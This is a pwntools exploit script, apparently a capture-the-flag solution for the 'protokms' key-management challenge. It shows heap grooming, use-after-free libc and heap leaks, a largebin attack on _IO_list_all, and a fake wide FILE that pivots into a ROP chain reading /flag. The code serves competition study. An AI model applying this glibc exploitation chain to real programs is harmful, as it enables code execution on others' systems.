#!/usr/bin/python3
# 第三届「长城杯」防护赛总决赛 · protokms · 作者 exp（自然 / 先知 92219 原样保留）
# 依赖：kms.proto 需先用 protoc 生成 Python 桩：
#   protoc --python_out=. kms.proto        # 生成 kms_pb2.py
# 附件（题目原始文件）：protokms / ld-linux-x86-64.so.2 / libc.so.6 / kms.proto / libprotobuf-c.so.1
from pwn import *
from kms_pb2 import Credential
from kms_pb2 import KmsRequest
from kms_pb2 import KmsResponse
context.terminal = ['tmux', 'split-window', '-l 100']

context(log_level="debug", os="linux", arch="amd64")

pr = lambda x: success('\x1b[01;38;5;214m' + hex(x) + '\x1b[0m')
sl = lambda x: p.sendline(x)
s = lambda x: p.send(x)
rt = lambda x: p.recvuntil(x)
ru = lambda x: u64(p.recvn(x).ljust(8, b'\x00'))
ri = lambda x: int(p.recvn(x), 16)
it = lambda: p.interactive()

file_name = './protokms'
ld_name = './ld-linux-x86-64.so.2'
libc_name = './libc.so.6'
libpath = '.'
p = process([ld_name, '--library-path', libpath, file_name])
# p = remote("HOST", PORT)
elf = ELF(file_name, checksec=False)
libc = ELF(libc_name, checksec=False)


pie = 1


def dbg(*addrs):
    pay = ''
    if pie:
        for i in addrs:
            pay += 'b *$rebase( ' + str(i) + ')' + '\n'
    else:
        for i in addrs:
            pay += 'b *' + str(i) + '\n'
    gdb.attach(p, pay)


def get_cred(id, name, size, key):
    return [id, name, size, key]


def get_req(action, cred):
    req = KmsRequest()
    req.action = action
    req.cred.id = cred[0]
    req.cred.service_name = cred[1]
    req.cred.key_size = cred[2]
    req.cred.secret_key = cred[3]

    return req.SerializeToString()


def recv_resp():
    size = u16(p.recvn(2))
    data = p.recvn(size)
    resp = KmsResponse()
    resp.ParseFromString(data)
    return resp


def add(id, name, key_size, content):
    cred = get_cred(id, name, key_size, content)
    pay = get_req(0, cred)
    length = p16(len(pay))
    s(length + pay)
    return recv_resp()


def free(id):
    cred = get_cred(id, 'aaa', 0, b"aaa")
    pay = get_req(3, cred)
    length = p16(len(pay))
    s(length + pay)
    return recv_resp()


def show(id):
    cred = get_cred(id, 'aaa', 0, b"aaa")
    pay = get_req(1, cred)
    length = p16(len(pay))
    s(length + pay)
    return recv_resp()


def edit(id, size, content):
    cred = get_cred(id, 'aaa', size, content)
    pay = get_req(2, cred)
    length = p16(len(pay))
    s(length + pay)
    return recv_resp()


def debug():
    gdb.attach(p)
    pause()


# ---------- 阶段 1：预热 tcache（TCACHE_FILL_COUNT = 7） ----------
for i in range(7):
    add(i, 'aaa', 0x100, b'a')
    free(i)

for i in range(7):
    add(i, 'aaa', 0x80, b'a')
    free(i)

for i in range(7):
    add(i, 'aaa', 0x130, b'a')
    free(i)

for i in range(7):
    add(i, 'aaa', 0x210, b'a')
    free(i)

# ---------- 阶段 2：从 top 切两刀 ----------
add(0, 'aaa', 0x120, b'a' * 0x120)
free(0)

add(0, 'aaa', 0x210, b'a' * 0x210)
free(0)

# ---------- 阶段 3：失败 CREATE + 复用 -> stale alias ----------
add(0, 'aaa', 0x100, b'a' * 0x100)
add(1, 'aaa', 0x100, b'a' * 0x100)
add(2, 'aaa', 0x100, b'a' * 0x100)
add(7, 'aaa', 0x100, b'a' * 0x100)
add(8, "aaa", 0x3f0, b'a' * 0x100)
add(9, "aaa", 0x100, b'a' * 0x100)
add(10, "aaa", 0x100, b'a' * 0x100)
add(11, "aaa", 0x100, b'a' * 0x100)
add(12, "aaa", 0x100, b'a' * 0x100)
add(13, "aaa", 0x300, b'a')

free(0)
# 拿到第一块 uaf 的堆块（失败 CREATE：key_size=0x100 < len=0x120）
add(0, 'aaa', 0x100, b'a' * 0x120)

add(3, 'aaa', 0x100, b'a' * 0x100)
# 拿到第二块 uaf 的堆块

free(1)
add(1, 'aaa', 0x100, b'a' * 0x120)

free(0)
free(7)

# ---------- 阶段 4：泄 libc + heap ----------
resp = show(3)
leak = resp.cred.secret_key
libc.address = u64(leak[:6].ljust(8, b'\x00')) - 0x21ace0
pr(libc.address)
heap = u64(leak[8:14].ljust(8, b'\x00'))
pr(heap)

# ---------- 阶段 5：伪造 largebin victim ----------
add(4, 'aaa', 0x210, b'a')
add(5, 'aaa', 0x100, b'a')
free(4)

add(4, "aaa", 0x130, b'a')
add(6, "aaa", 0x80, b'a' * 0x100)   # 失败 CREATE -> stale slot 6
free(4)

target = libc.sym["_IO_list_all"]

pay = b'a' * 0x100 + flat(0, 0x421, 0, 0, 0, 0, 0, 0x431)
pay = pay.ljust(0x210, b'\0')
add(4, 'aaa', 0x210, pay)

# 修补被重叠区域覆盖的四个小 chunk 头，否则 _int_free 一致性检查崩溃
edit(8, 0x3f0, b'a' * 0xe0 + flat(0, 0x21, 0, 0, 0, 0x21, 0, 0, 0, 0x21, 0, 0, 0, 0x21))

free(6)   # 0x430 进入 unsorted bin
free(10)

add(10, 'aaa', 0x100, b'a')

# ---------- 阶段 7：改 _IO_list_all ----------
pay = b'a' * 0x100 + flat(0, 0x421, 0, 0, 0, 0, 0, 0x431, 0, 0, 0, target - 0x20)
pay = pay.ljust(0x210, b'\0')
edit(4, 0x210, pay)

free(1)
free(12)
add(12, 'aaa', 0x100, b'a')   # 触发 unsorted -> largebin 排序

# ---------- 阶段 9：ORW 链布置在 slot 13 ----------
rax = next(libc.search(asm("pop rax;ret"), executable=True))
rdi = next(libc.search(asm("pop rdi;ret"), executable=True))
rsi = next(libc.search(asm("pop rsi;ret"), executable=True))
rdx = next(libc.search(asm("pop rdx;pop r12;ret"), executable=True))
add_r10_rdx = libc.address + 0x142da9
syscall = next(libc.search(asm("syscall;ret"), executable=True))

heap_addr = heap + 0x960
pay = flat({
    0x0: heap_addr + 0xb0,
    0x8: b'/flag\x00\x00\0',
    0xa0: heap_addr + 0xb0,
    0xa8: rax
}, filler=p64(heap))   # 其余位置必须是一个地址，否则会报错

pay = pay.ljust(0xb0, b'\x00')

addr = heap_addr + 0x8    # '/flag' 地址
addr2 = heap_addr + 0x10  # 存放 flag 的地址

# openat2(437, AT_FDCWD, "/flag", size=0x18) —— size 参数走 r10
pay += flat(437, rdi, -0x64, rsi, addr, rdx, 0x18, 0, add_r10_rdx, rdx, heap + 0x20, 0, syscall)
pay += flat(rax, 0, rdi, 3, rsi, addr2, rdx, 0x30, 0, syscall)
pay += flat(rax, 1, rdi, 1, rsi, addr2, syscall)

pay = pay.ljust(0x210, b'\0')

edit(13, 0x210, pay)

# ---------- 阶段 8：fake wide FILE ----------
fake_addr = heap - 0x220   # 自己的地址
wide_data_offset = 0x0
pay = flat({
    0x0: b"/bin/sh\0",                                        # _flags = rdi
    0x8 + wide_data_offset: p64(1),                           # wide->data->write_base and mode
    0x10 + wide_data_offset: p64(heap_addr),                  # wide->data->write_ptr and rdx
    0x18 + wide_data_offset: p64(libc.sym["setcontext"] + 0x3d),   # call
    0x88: p64(fake_addr + 0x30),                              # _lock = 可写地址 == 0
    0xa0: p64(fake_addr - 0x10 + wide_data_offset),           # wide_data
    0xc0: p64(1),                                             # mode
    0xd0 + wide_data_offset: p64(fake_addr + wide_data_offset),  # rax
    0xd8: p64(libc.sym["_IO_wfile_jumps"] + 0x30)             # vtable
}, filler=b'\0')

pd = b'a' * 0x100 + pay
pd = pd.ljust(0x210, b'\0')

edit(4, 0x210, pd)

# ---------- 阶段 10：非法包长触发退出 -> 刷 _IO_list_all ----------
# gdb.attach(p, "b _IO_switch_to_wget_mode")
s(p16(0x1000))

it()
